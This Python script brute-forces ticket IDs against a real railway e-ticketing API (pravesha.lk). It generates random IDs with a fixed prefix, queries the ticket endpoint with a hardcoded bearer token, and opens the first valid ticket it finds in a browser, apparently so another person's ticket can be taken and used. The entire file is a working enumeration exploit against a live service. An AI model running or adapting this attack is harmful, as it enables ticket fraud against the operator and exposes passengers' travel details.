import requests
import random
import string
import webbrowser
import time

# Paste your Bearer token here
BEARER_TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6Im9wZW5fdXNlciIsInN1YiI6Im9wZW5fdXNlcl9pZCIsImVtYWlsIjoib3Blbl91c2VyX2VtYWlsIiwibmFtZSI6Im9wZW5fdXNlcl9uYW1lIiwiaWF0IjoxNzU2MTc3OTIyLCJleHAiOjE3NTY0MzcxMjJ9.5edCnxRTjQQfxL1PfORRu75RgL7C-w6TOFe-7ibfP58"  # <-- Replace with full token from screenshot

def generate_ticket_id():
    prefix = "TKCMWEB0825"
    suffix = ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
    return prefix + suffix

def check_ticket_validity(ticket_id):
    url = "https://api.pravesha.lk/passenger-ops-service/api/v1/ticket"
    headers = {
        "Content-Type": "application/json",
        "Authorization": f"Bearer {BEARER_TOKEN}"
    }
    payload = {
        "ticketId": ticket_id
    }

    try:
        response = requests.post(url, json=payload, headers=headers)
        if response.status_code == 201:
            data = response.json()
            if data.get("success") is True and data.get("data"):
                ticket_info = data["data"]
                print(f"\n✅ VALID TICKET FOUND: {ticket_id}")
                print(f"From: {ticket_info['fromStation']} → To: {ticket_info['toStation']}")
                print(f"Date: {ticket_info['travelDate']} | Class: {ticket_info['class']}")
                print(f"Status: {ticket_info['status']} | Type: {ticket_info['ticketType']}")
                return True
            else:
                print(f"❌ INVALID: {ticket_id}")
        else:
            print(f"⚠️ Unexpected status {response.status_code} for {ticket_id}")
    except Exception as e:
        print(f"⚠️ Exception for {ticket_id}: {e}")
    return False

# Optional test for your real ticket
# check_ticket_validity("TKCMWEB0825XPTR453B")

# Keep running until a valid ticket is found (loop with generated values)
while True:
    ticket_id = generate_ticket_id()
    if check_ticket_validity(ticket_id):
        ticket_url = f"https://pravesha.lk/en/eticket?ticketid={ticket_id}"
        print(f"\n🌐 Opening ticket in browser: {ticket_url}")
        webbrowser.open(ticket_url)
        break
    time.sleep(0.5)
